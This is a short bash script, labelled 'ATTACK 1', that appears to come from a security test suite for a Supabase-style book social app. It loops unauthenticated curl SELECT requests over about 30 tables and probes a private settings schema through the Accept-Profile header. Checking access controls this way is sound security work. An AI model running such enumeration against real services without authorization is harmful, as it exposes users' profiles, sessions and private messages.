#!/usr/bin/env bash
# ATTACK 1: Unauthenticated (anon key only, NO user token) SELECT on every table.
source "$(dirname "$0")/common.sh"
TABLES="profiles user_books notes likes replies friendships sessions activity vibes book_tropes books clubs club_members club_posts club_post_replies club_post_likes buddy_reads buddy_members buddy_messages ebook_files reports blocks push_subscriptions invite_codes reading_places dog_ears read_invites"
for t in $TABLES; do
  echo "===== $t ====="
  curl -s -w $'\n__HTTP__%{http_code}\n' "$URL/rest/v1/$t?select=*&limit=3" -H "apikey: $ANON"
done
echo "===== private.settings (via schema header) ====="
curl -s -w $'\n__HTTP__%{http_code}\n' "$URL/rest/v1/settings?select=*" -H "apikey: $ANON" -H "Accept-Profile: private"
